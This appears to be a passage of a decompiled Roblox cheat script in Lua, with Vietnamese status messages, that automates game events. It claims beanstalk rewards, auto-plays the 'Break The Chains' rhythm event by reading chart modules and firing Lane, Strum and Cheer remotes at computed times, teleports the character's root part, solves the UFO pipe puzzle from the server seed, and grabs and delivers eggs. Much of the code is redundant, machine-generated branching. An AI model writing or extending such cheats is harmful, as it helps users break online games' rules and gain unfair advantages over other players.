			return
		end

		local v2 = v

		if v2 == 4 then
			tbl17.Status("AutoBeanstalk", "Đang lấy trứng khổng lồ")
			tbl3.Fire("RE/BeanstalkEvent/AskStealEgg")
			task.wait(1)
			return
		end

		if v2 >= 5 and localPlayer:GetAttribute("BeanstalkClaimed") ~= true then
			tbl17.Status("AutoBeanstalk", "Đang nhận thưởng cây đậu")
			tbl3.Fire("RE/BeanstalkEvent/AskClaimReward", true)
			task.wait(2)
			tbl17.Pause(15)
			return
		end

		tbl17.Pause(5)
		return
	end
end

tbl17.Add("Cây đậu thần", 76, "AutoBeanstalk", function()
	local num = tonumber(Players.LocalPlayer:GetAttribute("BeanstalkStage"))

	if not num then
		return false
	end

	if not tbl17.Want("AutoBeanstalk") then
		return false
	end

	if not tbl17.Admin("BeanstalkEvent") then
		return false
	end

	if num >= 5 then
		return Players.LocalPlayer:GetAttribute("BeanstalkClaimed") ~= true
	end
	local flag2 = num == 1 or num == 2 or num == 4

	return flag2
end, tbl17.Beanstalk)

tbl17.Chains.Load = function()
	local chains = tbl17.Chains

	if chains.Config and chains.Rhythm and chains.Layout and chains.Remotes then
		return true
	end

	local breakTheChains = ReplicatedStorage:FindFirstChild("BreakTheChains")
	local config

	if breakTheChains then
		local v = breakTheChains
		breakTheChains = breakTheChains:FindFirstChild("Remotes")
		config = v
	else
		config = breakTheChains
	end

	local rhythm

	if config then
		local v = config
		config = config:FindFirstChild("Config")
		rhythm = v
	else
		rhythm = config
	end

	local layout

	if rhythm then
		local v = rhythm
		rhythm = rhythm:FindFirstChild("Rhythm")
		layout = v
	else
		layout = rhythm
	end

	local flags

	if layout then
		local v = layout
		layout = layout:FindFirstChild("Layout")
		flags = v
	else
		flags = layout
	end

	flags = flags and flags:FindFirstChild("Flags")

	if not breakTheChains then
		return false
	end

	if not config then
		return false
	end

	if not rhythm then
		return false
	end

	if not layout then
		return false
	end

	local ok, result = pcall(require, config)
	local ok2, result2 = pcall(require, rhythm)
	local ok3, result3 = pcall(require, layout)
	local ok4, result4 = pcall(require, flags)

	if not ok then
		return false
	end

	local v = result
	local v2 = ok2
	local v3 = result2
	local v4 = ok3
	local v5 = result3
	local v6 = ok4
	local v7 = result4

	if not v2 then
		return false
	end

	local v8 = v3
	local v9 = v4
	local v10 = v5
	local v11 = v6
	local v12 = v7

	if not v9 then
		return false
	end

	local v13 = v10
	local v14 = v11
	local v15 = v12

	if type(v) ~= "table" then
		return false
	end

	if type(v8) ~= "table" then
		return false
	end

	if type(v13) ~= "table" then
		return false
	end

	chains.Config = v
	chains.Rhythm = v8
	chains.Layout = v13
	local v16

	if v14 then
		v16 = v15 or nil
	else
		v16 = nil
	end

	chains.Flags = v16
	chains.Remotes = breakTheChains
	if chains.Bound then
		return true
	end
	local lane = breakTheChains:FindFirstChild("Lane")
	local verdict = breakTheChains:FindFirstChild("Verdict")
	local unlocked = breakTheChains:FindFirstChild("Unlocked")
	local cheerTotal = breakTheChains:FindFirstChild("CheerTotal")
	local v17 = lane
	local v18, v19, v20, v21

	if v17 then
		v18 = verdict
		v19 = unlocked
		v20 = cheerTotal
		local v22 = v17

		if v22:IsA("RemoteEvent") then
			tbl2.Connect(v22.OnClientEvent, function(arg)
				if type(arg) == "number" then
					chains.Lane = math.clamp(math.floor(arg), 1, 3)
				end
			end)

			if v18 then
				if v18:IsA("RemoteEvent") then
					tbl2.Connect(v18.OnClientEvent, function(arg, arg2, verified)
						if type(verified) == "number" then
							chains.Verified = verified
							return
						end
					end)

					if v19 then
						v21 = v20

						if v19:IsA("RemoteEvent") then
							tbl2.Connect(v19.OnClientEvent, function()
								chains.Unlocked = true
								if chains.Alerted then
									return
								end
								chains.Alerted = true
								tbl17.Alert("Break The Chains", "Đã mở khóa Bowl Guitar")
							end)

							if v21 and v21:IsA("UnreliableRemoteEvent") then
								tbl2.Connect(v21.OnClientEvent, function(cheerTotal2)
									if type(cheerTotal2) == "number" then
										chains.CheerTotal = cheerTotal2
									end
								end)
							end
						elseif v21 then
							if v21:IsA("UnreliableRemoteEvent") then
								tbl2.Connect(v21.OnClientEvent, function(cheerTotal2)
									if type(cheerTotal2) == "number" then
										chains.CheerTotal = cheerTotal2
									end
								end)
							end
						end
					else
						v21 = v20

						if v21 and v21:IsA("UnreliableRemoteEvent") then
							tbl2.Connect(v21.OnClientEvent, function(cheerTotal2)
								if type(cheerTotal2) == "number" then
									chains.CheerTotal = cheerTotal2
								end
							end)
						end
					end
				else
					v21 = v20

					if v19 then
						if v19:IsA("RemoteEvent") then
							tbl2.Connect(v19.OnClientEvent, function()
								chains.Unlocked = true
								if chains.Alerted then
									return
								end
								chains.Alerted = true
								tbl17.Alert("Break The Chains", "Đã mở khóa Bowl Guitar")
							end)

							if v21 and v21:IsA("UnreliableRemoteEvent") then
								tbl2.Connect(v21.OnClientEvent, function(cheerTotal2)
									if type(cheerTotal2) == "number" then
										chains.CheerTotal = cheerTotal2
									end
								end)
							end
						elseif v21 then
							if v21:IsA("UnreliableRemoteEvent") then
								tbl2.Connect(v21.OnClientEvent, function(cheerTotal2)
									if type(cheerTotal2) == "number" then
										chains.CheerTotal = cheerTotal2
									end
								end)
							end
						end
					elseif v21 then
						if v21:IsA("UnreliableRemoteEvent") then
							tbl2.Connect(v21.OnClientEvent, function(cheerTotal2)
								if type(cheerTotal2) == "number" then
									chains.CheerTotal = cheerTotal2
								end
							end)
						end
					end
				end
			else
				v21 = v20

				if v19 then
					if v19:IsA("RemoteEvent") then
						tbl2.Connect(v19.OnClientEvent, function()
							chains.Unlocked = true
							if chains.Alerted then
								return
							end
							chains.Alerted = true
							tbl17.Alert("Break The Chains", "Đã mở khóa Bowl Guitar")
						end)

						if v21 and v21:IsA("UnreliableRemoteEvent") then
							tbl2.Connect(v21.OnClientEvent, function(cheerTotal2)
								if type(cheerTotal2) == "number" then
									chains.CheerTotal = cheerTotal2
								end
							end)
						end
					elseif v21 then
						if v21:IsA("UnreliableRemoteEvent") then
							tbl2.Connect(v21.OnClientEvent, function(cheerTotal2)
								if type(cheerTotal2) == "number" then
									chains.CheerTotal = cheerTotal2
								end
							end)
						end
					end
				elseif v21 then
					if v21:IsA("UnreliableRemoteEvent") then
						tbl2.Connect(v21.OnClientEvent, function(cheerTotal2)
							if type(cheerTotal2) == "number" then
								chains.CheerTotal = cheerTotal2
							end
						end)
					end
				end
			end
		elseif v18 then
			if v18:IsA("RemoteEvent") then
				tbl2.Connect(v18.OnClientEvent, function(arg, arg2, verified)
					if type(verified) == "number" then
						chains.Verified = verified
						return
					end
				end)

				if v19 then
					v21 = v20

					if v19:IsA("RemoteEvent") then
						tbl2.Connect(v19.OnClientEvent, function()
							chains.Unlocked = true
							if chains.Alerted then
								return
							end
							chains.Alerted = true
							tbl17.Alert("Break The Chains", "Đã mở khóa Bowl Guitar")
						end)

						if v21 and v21:IsA("UnreliableRemoteEvent") then
							tbl2.Connect(v21.OnClientEvent, function(cheerTotal2)
								if type(cheerTotal2) == "number" then
									chains.CheerTotal = cheerTotal2
								end
							end)
						end
					elseif v21 then
						if v21:IsA("UnreliableRemoteEvent") then
							tbl2.Connect(v21.OnClientEvent, function(cheerTotal2)
								if type(cheerTotal2) == "number" then
									chains.CheerTotal = cheerTotal2
								end
							end)
						end
					end
				else
					v21 = v20

					if v21 and v21:IsA("UnreliableRemoteEvent") then
						tbl2.Connect(v21.OnClientEvent, function(cheerTotal2)
							if type(cheerTotal2) == "number" then
								chains.CheerTotal = cheerTotal2
							end
						end)
					end
				end
			else
				v21 = v20

				if v19 then
					if v19:IsA("RemoteEvent") then
						tbl2.Connect(v19.OnClientEvent, function()
							chains.Unlocked = true
							if chains.Alerted then
								return
							end
							chains.Alerted = true
							tbl17.Alert("Break The Chains", "Đã mở khóa Bowl Guitar")
						end)

						if v21 and v21:IsA("UnreliableRemoteEvent") then
							tbl2.Connect(v21.OnClientEvent, function(cheerTotal2)
								if type(cheerTotal2) == "number" then
									chains.CheerTotal = cheerTotal2
								end
							end)
						end
					elseif v21 then
						if v21:IsA("UnreliableRemoteEvent") then
							tbl2.Connect(v21.OnClientEvent, function(cheerTotal2)
								if type(cheerTotal2) == "number" then
									chains.CheerTotal = cheerTotal2
								end
							end)
						end
					end
				elseif v21 then
					if v21:IsA("UnreliableRemoteEvent") then
						tbl2.Connect(v21.OnClientEvent, function(cheerTotal2)
							if type(cheerTotal2) == "number" then
								chains.CheerTotal = cheerTotal2
							end
						end)
					end
				end
			end
		else
			v21 = v20

			if v19 then
				if v19:IsA("RemoteEvent") then
					tbl2.Connect(v19.OnClientEvent, function()
						chains.Unlocked = true
						if chains.Alerted then
							return
						end
						chains.Alerted = true
						tbl17.Alert("Break The Chains", "Đã mở khóa Bowl Guitar")
					end)

					if v21 and v21:IsA("UnreliableRemoteEvent") then
						tbl2.Connect(v21.OnClientEvent, function(cheerTotal2)
							if type(cheerTotal2) == "number" then
								chains.CheerTotal = cheerTotal2
							end
						end)
					end
				elseif v21 then
					if v21:IsA("UnreliableRemoteEvent") then
						tbl2.Connect(v21.OnClientEvent, function(cheerTotal2)
							if type(cheerTotal2) == "number" then
								chains.CheerTotal = cheerTotal2
							end
						end)
					end
				end
			elseif v21 then
				if v21:IsA("UnreliableRemoteEvent") then
					tbl2.Connect(v21.OnClientEvent, function(cheerTotal2)
						if type(cheerTotal2) == "number" then
							chains.CheerTotal = cheerTotal2
						end
					end)
				end
			end
		end
	else
		v18 = verdict
		v19 = unlocked
		v20 = cheerTotal

		if v18 then
			if v18:IsA("RemoteEvent") then
				tbl2.Connect(v18.OnClientEvent, function(arg, arg2, verified)
					if type(verified) == "number" then
						chains.Verified = verified
						return
					end
				end)

				if v19 then
					v21 = v20

					if v19:IsA("RemoteEvent") then
						tbl2.Connect(v19.OnClientEvent, function()
							chains.Unlocked = true
							if chains.Alerted then
								return
							end
							chains.Alerted = true
							tbl17.Alert("Break The Chains", "Đã mở khóa Bowl Guitar")
						end)

						if v21 and v21:IsA("UnreliableRemoteEvent") then
							tbl2.Connect(v21.OnClientEvent, function(cheerTotal2)
								if type(cheerTotal2) == "number" then
									chains.CheerTotal = cheerTotal2
								end
							end)
						end
					elseif v21 then
						if v21:IsA("UnreliableRemoteEvent") then
							tbl2.Connect(v21.OnClientEvent, function(cheerTotal2)
								if type(cheerTotal2) == "number" then
									chains.CheerTotal = cheerTotal2
								end
							end)
						end
					end
				else
					v21 = v20

					if v21 and v21:IsA("UnreliableRemoteEvent") then
						tbl2.Connect(v21.OnClientEvent, function(cheerTotal2)
							if type(cheerTotal2) == "number" then
								chains.CheerTotal = cheerTotal2
							end
						end)
					end
				end
			else
				v21 = v20

				if v19 then
					if v19:IsA("RemoteEvent") then
						tbl2.Connect(v19.OnClientEvent, function()
							chains.Unlocked = true
							if chains.Alerted then
								return
							end
							chains.Alerted = true
							tbl17.Alert("Break The Chains", "Đã mở khóa Bowl Guitar")
						end)

						if v21 and v21:IsA("UnreliableRemoteEvent") then
							tbl2.Connect(v21.OnClientEvent, function(cheerTotal2)
								if type(cheerTotal2) == "number" then
									chains.CheerTotal = cheerTotal2
								end
							end)
						end
					elseif v21 then
						if v21:IsA("UnreliableRemoteEvent") then
							tbl2.Connect(v21.OnClientEvent, function(cheerTotal2)
								if type(cheerTotal2) == "number" then
									chains.CheerTotal = cheerTotal2
								end
							end)
						end
					end
				elseif v21 then
					if v21:IsA("UnreliableRemoteEvent") then
						tbl2.Connect(v21.OnClientEvent, function(cheerTotal2)
							if type(cheerTotal2) == "number" then
								chains.CheerTotal = cheerTotal2
							end
						end)
					end
				end
			end
		else
			v21 = v20

			if v19 then
				if v19:IsA("RemoteEvent") then
					tbl2.Connect(v19.OnClientEvent, function()
						chains.Unlocked = true
						if chains.Alerted then
							return
						end
						chains.Alerted = true
						tbl17.Alert("Break The Chains", "Đã mở khóa Bowl Guitar")
					end)

					if v21 and v21:IsA("UnreliableRemoteEvent") then
						tbl2.Connect(v21.OnClientEvent, function(cheerTotal2)
							if type(cheerTotal2) == "number" then
								chains.CheerTotal = cheerTotal2
							end
						end)
					end
				elseif v21 then
					if v21:IsA("UnreliableRemoteEvent") then
						tbl2.Connect(v21.OnClientEvent, function(cheerTotal2)
							if type(cheerTotal2) == "number" then
								chains.CheerTotal = cheerTotal2
							end
						end)
					end
				end
			elseif v21 then
				if v21:IsA("UnreliableRemoteEvent") then
					tbl2.Connect(v21.OnClientEvent, function(cheerTotal2)
						if type(cheerTotal2) == "number" then
							chains.CheerTotal = cheerTotal2
						end
					end)
				end
			end
		end
	end

	chains.Bound = true
	return true
end

tbl17.Chains.Live = function()
	local chains = tbl17.Chains
	if chains.Load() then
		return type(Workspace:GetAttribute(chains.Config.Attributes.Show)) == "number"
	end
	return false
end

tbl17.Chains.Prepare = function(songStart)
	local chains = tbl17.Chains
	local rhythm = chains.Rhythm
	local ok, result = pcall(rhythm.BuildTimeline, Workspace:GetAttribute(chains.Config.Attributes.Practice) == true)

	if not ok then
		return false
	end

	local v = result

	if type(v) ~= "table" then
		return false
	end

	local ok2, result2 = pcall(rhythm.PracticeNotes, v)

	if not ok2 then
		return false
	end

	local v2 = result2

	if type(v2) ~= "table" then
		return false
	end

	local v3 = ipairs
	local chartNotes = rhythm.ChartNotes
	local v4, v5, tbl26

	if chartNotes then
		v4 = v2
		v5 = v3
		tbl26 = chartNotes
	else
		v4 = v2
		v5 = v3
		tbl26 = {}
	end

	for _, v6 in v5(tbl26) do
		table.insert(v4, v6)
	end

	table.sort(v4, function(arg, arg2)
		return (tonumber(arg.T) or math.huge) < (tonumber(arg2.T) or math.huge)
	end)

	chains.Notes = v4
	chains.SongStart = songStart
	chains.Next = 1
	chains.Fired = 0
	chains.Missed = 0
	chains.Lane = tonumber(Players.LocalPlayer:GetAttribute(chains.Config.Attributes.PlayerLane))
		or chains.Config.Lanes.DefaultLane
		or 2
	local n = Workspace:GetServerTimeNow() - songStart
	local num = tonumber(chains.Config.Timing.Window)
	local v6, n2

	if num then
		v6 = n
		n2 = num
	else
		v6 = n
		n2 = 0.18
	end

	while v4[chains.Next] do
		local v7 = v4
		local v8 = v6
		local v9 = n2
		local v10 = v7
		local num2 = tonumber(v10[chains.Next].T)
		local huge

		if num2 then
			local v11 = v8
			local v12 = v9
			v4 = v10
			v6 = v11
			n2 = v12
			huge = num2
		else
			local v11 = v8
			local v12 = v9
			v4 = v10
			v6 = v11
			n2 = v12
			huge = math.huge
		end

		if huge < v6 - n2 then
			chains.Next = chains.Next + 1
			chains.Missed = chains.Missed + 1
			continue
		end

		break
	end

	return true
end

tbl17.Chains.Place = function(arg)
	local chains = tbl17.Chains
	local character = Players.LocalPlayer.Character
	local humanoidRootPart = character and character:FindFirstChild("HumanoidRootPart")
	character = character and character:FindFirstChildOfClass("Humanoid")

	if humanoidRootPart then
		if not humanoidRootPart:IsA("BasePart") then
			return
		end

		if not character then
			return
		end

		if character.Health <= 0 then
			return
		end

		if character.WalkSpeed < (tonumber(chains.Config.Lanes.SlideReadyWalkSpeed) or 300) then
			return
		end
		local origin = chains.Layout.Origin
		local v = chains.Layout.LaneOffsets[arg]
		local n = tonumber(Players.LocalPlayer:GetAttribute(chains.Config.Attributes.PlayerSlot)) or 0

		if typeof(origin) ~= "CFrame" then
			return
		end

		if type(v) ~= "number" then
			return
		end

		local n2 = origin.Position + origin.LookVector * chains.Layout.RowDepth + origin.RightVector * (v + n)
		local vector = Vector3.new(n2.X, humanoidRootPart.Position.Y, n2.Z)
		if (humanoidRootPart.Position - vector).Magnitude > 120 then
			return
		end
		humanoidRootPart.CFrame = CFrame.lookAt(vector, vector + origin.LookVector)
		humanoidRootPart.AssemblyLinearVelocity = Vector3.new(0, humanoidRootPart.AssemblyLinearVelocity.Y, 0)
		return
	end
end

tbl17.Chains.Step = function()
	local D = tbl17.Chains
	if not (tbl17.Want("AutoBreakTheChains")) then
		return
	end
	if not (D.Load()) then
		return
	end
	local j = D.Config.Attributes
	local Y, N = Workspace:GetAttribute(j.Show), Workspace:GetAttribute(j.SongStart)
	if type(Y) ~= "number" then
		return
	elseif type(N) ~= "number" then
		return
	end
	if D.Show ~= Y then
		D.Show = Y
		D.Alerted = false
		D.Unlocked = Players.LocalPlayer:GetAttribute(j.PlayerGuitar) == true
		tbl17.Alert(
			"Break The Chains",
			"S\225\187\177 ki\225\187\135n \196\145\195\163 b\225\186\175t \196\145\225\186\167u"
		)
	end
	if D.SongStart ~= N and not (D.Prepare(N)) then
		return
	end
	local V, o = D.Notes and D.Notes[D.Next], Workspace:GetServerTimeNow() - N
	while V and (tonumber(V.T) or 1 / 0) < o - (tonumber(D.Config.Timing.Window) or 0.18) do
		D.Next = D.Next + 1
		D.Missed = D.Missed + 1
		V = D.Notes[D.Next]
	end
	if V then
		local E, i, A, c =
			tonumber(V.Lane) or 0,
			tonumber(V.T) or 1 / 0,
			D.Remotes:FindFirstChild("Lane"),
			D.Remotes:FindFirstChild("Strum")
		if E > 0 and E ~= D.Lane and i - o <= 0.2 and A and A:IsA("RemoteEvent") then
			D.Lane = E
			A:FireServer(E)
		end
		if E > 0 and i - o <= 0.22 then
			D.Place(E)
		end
		if
			o >= i
			and o - i <= (tonumber(D.Config.Timing.Window) or 0.18)
			and (E == 0 or E == D.Lane)
			and c
			and c:IsA("RemoteEvent")
		then
			c:FireServer(tonumber(V.Index) or 0, o)
			D.Fired = D.Fired + 1
			D.Next = D.Next + 1
		end
	end
	o, N = Workspace:GetAttribute(j.Song), Players.LocalPlayer:FindFirstChildOfClass("PlayerGui")
	Y, j = N and (N:FindFirstChild("BTC_Cheer")), D.Remotes:FindFirstChild("Cheer")
	if o == "Encore" and Y and Y.Enabled and j and j:IsA("RemoteEvent") and tbl2.Every("BreakTheChainsCheer", 0.25) then
		j:FireServer(4)
		D.Cheered = D.Cheered + 4
	end
end

tbl17.Chains.Refresh = function()
	local chains = tbl17.Chains

	if chains.Load() then
		local attributes = chains.Config.Attributes
		local attribute = Workspace:GetAttribute(attributes.Show)
		local attribute2 = Workspace:GetAttribute(attributes.SongStart)
		local attribute3 = Workspace:GetAttribute(attributes.Song)

		if type(attribute) == "number" then
			local v = attribute2
			local v2 = attribute3
			local n = tonumber(chains.Config.Server.RewardCatches) or 20
			local unlocked = chains.Unlocked
			local v3, v4, v5

			if unlocked then
				v3 = v
				v4 = v2
				v5 = unlocked
			else
				local flag = Players.LocalPlayer:GetAttribute(attributes.PlayerGuitar) == true
				v3 = v
				v4 = v2
				v5 = flag
			end

			local v6, v7, n2

			if type(v3) == "number" then
				local n3 = math.max(math.floor(Workspace:GetServerTimeNow() - v3), 0)

				if n3 then
					v6 = v4
					v7 = v5
					n2 = n3
				else
					v6 = v4
					v7 = v5
					n2 = 0
				end
			else
				v6 = v4
				v7 = v5
				n2 = 0
			end

			local text = tbl17.Text
			local format = string.format
			local v8 = tostring
			local v9 = v6
			local v10, v11, v12, v13, v14, str

			if v9 then
				v10 = v7
				v11 = n2
				v12 = text
				v13 = format
				v14 = v8
				str = v9
			else
				v10 = v7
				v11 = n2
				v12 = text
				v13 = format
				v14 = v8
				str = "Break The Chains"
			end

			local v15 = v14(str)
			local n3 = math.floor(v11 / 60)
			local n4 = v11 % 60
			local verified = chains.Verified
			local v16, v17, v18, v19, v20, v21, str2

			if v10 then
				v16 = v12
				v17 = v13
				v18 = v15
				v19 = n3
				v20 = n4
				v21 = verified
				str2 = "đã mở khóa"
			else
				v16 = v12
				v17 = v13
				v18 = v15
				v19 = n3
				v20 = n4
				v21 = verified
				str2 = "đang chơi"
			end

			v16.BreakTheChains = v17("%s • %d:%02d\nGuitar %d / %d • %s", v18, v19, v20, v21, n, str2)

			if chains.CheerTotal then
				local text2 = tbl17.Text
				text2.BreakTheChains = text2.BreakTheChains .. "\nCheer " .. tbl4.Format(chains.CheerTotal)
			end

			return
		end

		chains.Show = nil
		chains.SongStart = nil
		chains.Notes = nil
		local concertAtTime = chains.Flags and chains.Flags.ConcertAtTime

		local ok, result = pcall(function()
			return concertAtTime and concertAtTime:Get()
		end)

		if ok then
			local v = result

			if type(v) == "number" then
				if v > Workspace:GetServerTimeNow() then
					tbl17.Text.BreakTheChains = "Bắt đầu sau " .. tbl17.Left(v):gsub("^ • ", "")
				else
					tbl17.Text.BreakTheChains = "Chờ server bật sự kiện"
				end
			else
				tbl17.Text.BreakTheChains = "Chờ server bật sự kiện"
			end
		else
			tbl17.Text.BreakTheChains = "Chờ server bật sự kiện"
		end

		return
	end

	tbl17.Text.BreakTheChains = "Sự kiện chưa được tải"
end

tbl17.Chore("Break The Chains tracker", 1, function()
	return true
end, tbl17.Chains.Refresh)

tbl2.Loop(0.05, tbl17.Chains.Step)

tbl17.UFO.Rotate = function(arg, arg2)
	local n = 0
	local n2 = arg2 + 0
	local n3 = 1

	if n + n3 <= n2 then
		local n4 = n + n3

		while true do
			arg = arg % 8 * 2 + math.floor(arg / 8)

			if n4 + n3 <= n2 then
				n4 += n3
			else
				break
			end
		end
	end

	return arg
end

tbl17.UFO.Solve = function(arg)
	local UFOSightingsPipePuzzle = tbl4.Require("Shared.Modules.UFOSightingsPipePuzzle")
	if not UFOSightingsPipePuzzle then
		return nil
	end
	local v = UFOSightingsPipePuzzle.Generate(arg)
	local tbl26 = {}
	local tbl27 = {}
	local tbl28 = { { -1, 0, 1 }, { 0, 1, 2 }, { 1, 0, 4 }, { 0, -1, 8 } }
	local tbl29 = { 4, 8, [4] = 1, [8] = 2 }
	local n = 25
	local n2 = 1
	local n3 = 0 + n2
	local n4 = 0 + n2

	while true do
		tbl27[n4] = 0
		local v2 = n3

		if not (n3 + n2 <= n) then
			break
		end

		n3 += n2
		n4 = v2 + n2
	end

	local fn

	fn = function(arg2, arg3, arg4, arg5)
		local n5 = (arg2 - 1) * 5 + arg3
		if tbl26[n5] then
			return false
		end
		tbl26[n5] = true
		local n6 = 3
		local n7 = 1

		local n9 = -1 + n7
		local n10 = -1 + n7

		while true do
			local rotate = tbl17.UFO.Rotate
			local v2 = tbl17.UFO.Base[v[arg2][arg3].Piece]
			local v3, n11, v4, v5, v6, v7, flag

			if v2 then
				local v8 = n9
				local v9 = n6
				local v10 = n7

				v3 = rotate
				n11 = v2
				v4 = v8
				v5 = v9
				v6 = v10
			else
				local v8 = n9
				local v9 = n6
				local v10 = n7

				v3 = rotate
				n11 = 0
				v4 = v8
				v5 = v9
				v6 = v10
			end

			local v8 = v3(n11, n10)
			local v9

			if bit32.band(v8, arg4) == 0 then
				v9 = v4
				n6 = v5
				n7 = v6
			else
				v9 = v4
				n6 = v5

				tbl27[n5] = n10
				n7 = v6

				local v11, v12, v13 = ipairs(tbl28)

				for _, v16 in v11, v12, v13 do
					local n14 = arg2 + v16[1]
					local n15 = arg3 + v16[2]

					if n14 >= 1 then
						local v17 = v9
						local v18 = n6
						local v19 = n7

						local v25 = n15
						local v26 = n14
						local v27 = v17
						local v28 = v18
						local v29 = v19

						if v26 <= 5 then
							if v25 >= 1 then
								if v25 <= 5 then
									if bit32.band(v8, v16[3]) == 0 then
										v9 = v27
										n6 = v28
										n7 = v29

										continue
									end

									if fn(v26, v25, tbl29[v16[3]], arg5 + 1) then
										return true
									end
									v9 = v27
									n6 = v28
									n7 = v29

									continue
								end

								v9 = v27
								n6 = v28
								n7 = v29

								continue
							end

							v9 = v27
							n6 = v28
							n7 = v29

							continue
						end

						v9 = v27
						n6 = v28
						n7 = v29
					end
				end
			end

			local v10 = v9

			if v9 + n7 <= n6 then
				n9 = v9 + n7
				n10 = v10 + n7
				continue
			end

			tbl26[n5] = nil
			return false
		end
	end

	local v2

	if fn(2, 1, 8, 1) then
		v2 = tbl27
	else
		v2 = nil
	end

	return v2
end

tbl17.UFO.Fetch = function(arg)
	if not arg and os.clock() - (tbl17.UFO.FetchedAt or -math.huge) < 0.8 then
		return tbl17.UFO.State
	end

	tbl17.UFO.FetchedAt = os.clock()
	local Fetch, v = tbl3.Invoke("RF/UFOSightings/Fetch", 4)

	if Fetch then
		local v2 = v

		if type(v2) == "table" then
			tbl17.UFO.State = v2
		end
	end

	return tbl17.UFO.State
end

tbl17.UFO.Position = function(arg)
	if typeof(arg) == "Vector3" then
		return arg
	end

	if typeof(arg) == "CFrame" then
		return arg.Position
	end

	if type(arg) == "table" then
		return tbl17.UFO.Position(arg.Position or arg.CFrame or arg.Destination)
	end
	return nil
end

tbl17.UFO.Station = function()
	local ufoSightingsStation = Workspace:FindFirstChild("UFOSightingsStation")
	return ufoSightingsStation and tbl17.Spot(ufoSightingsStation)
end

tbl17.UFO.Move = function(arg, arg2)
	if not arg then
		return false
	end

	if not tbl17.Prepare() then
		return false
	end

	local goTo = tbl7.GoTo
	local n = arg + Vector3.new(0, 3, 0)
	local n2

	if tbl.EventInstant then
		n2 = 420
	else
		n2 = nil
	end

	return goTo(n, n2, { Slack = arg2 or 8, Budget = 50 }) == "arrived"
end

tbl17.UFO.Repair = function()
	tbl17.Status("AutoUFO", "UFO: đang sửa máy giải mã")
	tbl17.UFO.Move(tbl17.UFO.Station(), 12)
	local Repair, v = tbl3.Invoke("RF/UFOSightings/Repair", 5, "Begin")

	if Repair then
		local v2 = v

		if type(v2) ~= "table" then
			return
		end

		if v2.Id == nil then
			return
		end

		if v2.Seed == nil then
			return
		end
		local v3 = tbl17.UFO.Solve(v2.Seed)
		local v4, v5

		if v3 then
			local v6 = v2
			v4 = v3
			v5 = v6
		else
			local v6 = v2
			v4 = v3
			v5 = v6
			error("UFO repair solver failed seed " .. tostring(v5.Seed))
		end

		tbl3.Invoke("RF/UFOSightings/Repair", 5, "Finish", { Id = v5.Id, Rotations = v4 })
		tbl17.UFO.Fetch(true)
		return
	end
end

tbl17.UFO.Decoder = function()
	local v = tbl17.Tool(function(arg)
		return arg:GetAttribute("UFOSignalDecoder") == true or arg.Name == "SignalDecoder"
	end)

	if v then
		tbl17.Equip(v)
	end
end

tbl17.UFO.ZoneSpot = function(arg)
	for _, v in pairs(tbl17.Eggs()) do
		if v.AreaId == arg then
			local v2 = tbl17.EggAt(v)
			if v2 then
				return v2
			end
		end
	end

	return nil
end

tbl17.UFO.Search = function()
	tbl17.UFO.Decoder()
	local v = tbl17.UFO.Fetch(true)
	if v.Decoded then
		return
	end
	local zones = tbl17.Capture.Zones
	local v2, required

	if type(v.Required) == "string" then
		local v3 = v
		v2 = zones
		required = v3.Required or v2[tbl17.UFO.Zone]
	else
		v2 = zones
		required = v2[tbl17.UFO.Zone]
	end

	tbl17.Status("AutoUFO", "UFO: dò tín hiệu tại " .. tostring(required))
	tbl17.UFO.Move(tbl17.UFO.ZoneSpot(required), 12)
	local now = os.clock()

	while os.clock() - now < 3 do
		if tbl17.Want("AutoUFO") then
			if tbl17.UFO.Fetch(true).Decoded then
				return
			end
			task.wait(0.25)
			continue
		end

		break
	end

	tbl17.UFO.Zone = tbl17.UFO.Zone % #v2 + 1
end

tbl17.UFO.Egg = function(arg)
	local v = tbl6.Root()
	local v2, v3, v4 = pairs(tbl17.Eggs())
	local v5 = nil
	local huge = math.huge

	for _, v8 in v2, v3, v4 do
		local v9 = tbl17.EggAt(v8)
		local num = tonumber(v8.CarrierUserId)
		local n3, v10, v11, v12, v13

		if num then
			n3 = num
		else
			n3 = 0
		end

		local magnitude, v14, v15, v16, v17

		if v then
			magnitude = v9
		else
			magnitude = v
		end

		magnitude = magnitude and (v.Position - v9).Magnitude or math.huge

		if v8.AreaId == arg and v9 and n3 == 0 then
			local v18 = magnitude

			if tbl17.UFO.Seen[v8.Uid] then
			elseif v18 < huge then
				v5 = v8
				huge = v18
			end
		end
	end

	return v5
end

tbl17.UFO.Deliver = function(arg)
	local v = tbl17.UFO.Egg(tostring(arg.Biome or ""))

	if v then
		tbl17.Status("AutoUFO", "UFO: lấy trứng " .. tostring(arg.Delivered or 0) .. "/3")

		if not tbl17.UFO.Move(tbl17.EggAt(v), 7) then
			return
		end

		if tbl17.Grab(v.Uid, 3) then
			local v2 = tbl17.UFO.Position(arg.Ufo)

			if not v2 then
				return
			end

			tbl17.Status("AutoUFO", "UFO: giao trứng " .. tostring((arg.Delivered or 0) + 1) .. "/3")
			tbl17.UFO.Move(v2 - Vector3.new(0, 39, 0), 12)
			task.wait(1)
			tbl17.UFO.Fetch(true)
			return
		end

		tbl17.UFO.Seen[v.Uid] = true
		return
	end

	tbl17.Status("AutoUFO", "UFO: chờ trứng ở " .. tostring(arg.Biome or "khu yêu cầu"))
	task.wait(1)
end

tbl17.UFO.CollectRock = function(arg)
	local rocks = arg.Rocks

	if type(rocks) ~= "table" then
		return false
	end

	if type(rocks.List) ~= "table" then
		return false
	end

	for _, v in ipairs(rocks.List) do
		local v2 = tbl17.UFO.Position(v)

		if v2 then
			tbl17.Status("AutoUFO", "UFO: nhặt Space Rock")
			tbl17.UFO.Move(v2, 10)
			tbl3.Fire("RE/UFOSightings/CollectRock", rocks.Id, v.Index)
			task.wait(0.25)
			return true
		end
	end

	return false
end

tbl17.UFO.Interior = function(arg)
	local rareUFOInterior = Workspace:FindFirstChild("RareUFOInterior")
	rareUFOInterior = rareUFOInterior and rareUFOInterior:FindFirstChild("Interactables")
	rareUFOInterior = rareUFOInterior and rareUFOInterior:FindFirstChild("Capsules")

	if not rareUFOInterior then
		return false
	end

	local v, v2, v3 = ipairs(rareUFOInterior:GetChildren())

	for _, v6 in v, v2, v3 do
		local find = table.find
		local broken = arg.Interior.Broken
		local v7, tbl26, v8, v9, v10, v11

		if broken then
			v7 = find
			tbl26 = broken
		else
			v7 = find

			tbl26 = {}
		end

		if v7(tbl26, v6.Name) then
			continue
		end

		local v16 = tbl17.Spot(v6)
		local v17, v18, v19, v20, v21

		if v16 then
			v17 = v16
		else
